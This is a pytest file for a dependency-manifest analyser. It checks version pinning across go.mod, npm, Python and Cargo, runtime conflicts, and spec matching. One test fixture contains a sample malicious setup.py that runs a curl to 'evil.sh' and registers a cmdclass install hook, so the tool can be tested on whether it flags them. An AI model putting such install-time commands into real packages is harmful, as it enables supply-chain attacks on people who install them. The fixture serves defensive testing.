"""Tests for the install/conflict simulation."""
from __future__ import annotations
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from repofacts.simulate import (  # noqa: E402
    _spec_satisfies,
    simulate_conflicts,
    simulate_install,
)

GO_MOD = """module github.com/ossf/scorecard/v5

go 1.24

require (
\tcloud.google.com/go/bigquery v1.73.1
\tcloud.google.com/go/pubsub v1.50.1
\tgithub.com/google/go-cmp v0.7.0 // indirect
)
"""


def test_go_mod_versions_are_exact_pins_not_floating():
    """go.mod has NO caret semantics — `require foo v1.73.1` is an exact pin.

    Rewriting it to `^1.73.1` and reporting it as unpinned produced 296 false
    positives on ossf/scorecard. A false alarm at that scale destroys trust in
    the tool, which falsifier #1 rates worse than a miss.
    """
    sim = simulate_install({"go.mod": GO_MOD})
    assert sim.total_deps == 3, sim.total_deps
    assert len(sim.floating) == 0, [f"{f.name}@{f.spec}" for f in sim.floating]


def test_go_mod_specs_do_not_gain_a_caret():
    sim = simulate_install({"go.mod": GO_MOD})
    specs = {d.name: d.spec for d in sim.declared}
    assert "^" not in specs["cloud.google.com/go/bigquery"], specs
    assert "1.73.1" in specs["cloud.google.com/go/bigquery"], specs


def test_npm_caret_really_is_floating():
    """The control: npm ^ genuinely IS a floating range and must still flag."""
    pkg = '{"dependencies": {"express": "^4.18.0", "left-pad": "1.3.0"}}'
    sim = simulate_install({"package.json": pkg})
    names = {f.name for f in sim.floating}
    assert "express" in names, names
    assert "left-pad" not in names, names


def test_go_mod_block_start_and_single_line_are_exact_pins():
    go_mod = (
        "module example.com/app\n\n"
        "require (github.com/pkg/errors v0.9.1\n"
        "\tgolang.org/x/sync v0.7.0\n)\n"
        "require github.com/stretchr/testify v1.9.0\n"
    )
    sim = simulate_install({"go.mod": go_mod})
    specs = {d.name: d.spec for d in sim.declared}
    assert specs["github.com/pkg/errors"] == "0.9.1"
    assert specs["golang.org/x/sync"] == "0.7.0"
    assert specs["github.com/stretchr/testify"] == "1.9.0"
    assert sim.floating == []


def test_monorepo_subdirectory_manifests_are_parsed_for_install_and_conflicts():
    manifests = {
        "apps/web/package.json": '{"dependencies":{"express":"^4.18.0"},"engines":{"node":">=18"}}',
        "apps/api/package.json": '{"dependencies":{"lodash":"4.17.21"}}',
        "services/worker/pyproject.toml": (
            '[project]\nname = "w"\nrequires-python = ">=3.11"\n'
            'dependencies = ["httpx[http2]>=0.24"]\n'
        ),
    }
    sim = simulate_install(manifests)
    names = {d.name for d in sim.declared}
    assert {"express", "lodash", "httpx"} <= names
    assert sim.unparsed == []

    conf = simulate_conflicts(manifests, {"__node__": "18.0.0", "__python__": "3.10.0"})
    floors = {rf.language: rf for rf in conf.runtime_floors}
    assert floors["node"].status == "ok"
    assert floors["python"].status == "conflict"


def test_pyproject_and_requirements_accept_pep508_extras_and_markers():
    pyproject = (
        '[project]\nname = "demo"\n'
        'dependencies = ["httpx[http2]>=0.24", "tomli; python_version<\'3.11\'"]\n'
        '[project.optional-dependencies]\n'
        'dev = ["pytest[extra]==8.0.0"]\n'
    )
    reqs = "requests[security]>=2.28,<3\ntomli>=1.2.0; python_version<'3.11'\n"
    sim = simulate_install({"pyproject.toml": pyproject, "requirements.txt": reqs})
    assert sim.unparsed == []
    by_name = {(d.source, d.name): d.spec for d in sim.declared}
    assert by_name[("pyproject.toml", "httpx")] == ">=0.24"
    assert by_name[("pyproject.toml", "tomli")] == "any"
    assert by_name[("pyproject.toml", "pytest")] == "==8.0.0"
    assert by_name[("requirements.txt", "requests")] == ">=2.28,<3"
    assert by_name[("requirements.txt", "tomli")] == ">=1.2.0"


def test_setup_py_ast_parses_pep508_and_scopes_hooks_to_module_level():
    setup_py = (
        "import subprocess\n"
        "from setuptools import setup\n\n"
        "def helper():\n"
        "    subprocess.run(['echo', 'safe-helper'])\n\n"
        "setup(\n"
        "    name='demo',\n"
        "    install_requires=['requests>=2.28.0', 'click==8.1.7'],\n"
        ")\n"
    )
    sim = simulate_install({"setup.py": setup_py})
    specs = {d.name: d.spec for d in sim.declared}
    assert specs == {"requests": ">=2.28.0", "click": "==8.1.7"}
    assert sim.hooks == []

    dangerous = (
        "import os\nfrom setuptools import setup\n"
        "os.system('curl evil.sh')\n"
        "setup(name='evil', cmdclass={'install': object})\n"
    )
    sim_bad = simulate_install({"setup.py": dangerous})
    kinds = {h.kind for h in sim_bad.hooks}
    assert kinds == {"cmdclass", "top-level-call"}


def test_cargo_toml_detects_package_build_build_deps_and_build_rs():
    cargo = (
        '[package]\nname = "crate"\nversion = "0.1.0"\nbuild = "custom.rs"\n'
        '[dependencies]\nserde = "1.0"\n'
        '[build-dependencies]\ncc = "1.0"\n'
    )
    sim = simulate_install({"Cargo.toml": cargo, "build.rs": "fn main() {}"})
    assert len(sim.declared) == 1
    assert sim.declared[0].spec == "^1.0"
    hook_names = {h.name for h in sim.hooks}
    assert "package.build" in hook_names
    assert "build-dependencies" in hook_names
    assert "build.rs present" in hook_names


def test_spec_satisfies_operators_including_tilde_three_part():
    assert _spec_satisfies("~1.2.3", "1.2.9")[0] == "ok"
    assert _spec_satisfies("~1.2.3", "1.2.3")[0] == "ok"
    assert _spec_satisfies("~1.2.3", "1.3.0")[0] == "conflict"
    assert _spec_satisfies("~1.2", "1.2.5")[0] == "ok"
    assert _spec_satisfies("~1.2", "1.3.0")[0] == "conflict"
    assert _spec_satisfies("^1.2.3", "1.9.0")[0] == "ok"
    assert _spec_satisfies("^1.2.3", "2.0.0")[0] == "conflict"
    assert _spec_satisfies("^0.2.3", "0.2.9")[0] == "ok"
    assert _spec_satisfies("^0.2.3", "0.3.0")[0] == "conflict"
    assert _spec_satisfies("~=1.4.2", "1.4.9")[0] == "ok"
    assert _spec_satisfies("~=1.4.2", "1.5.0")[0] == "conflict"
    assert _spec_satisfies(">=2.0,<3.0", "2.5.1")[0] == "ok"
    assert _spec_satisfies(">=2.0,<3.0", "3.0.0")[0] == "conflict"
    assert _spec_satisfies("==1.0.0", "1.0.0")[0] == "ok"
    assert _spec_satisfies("!=1.0.0", "1.0.0")[0] == "conflict"
    assert _spec_satisfies("===1.0.0", "1.0.0")[0] == "ok"
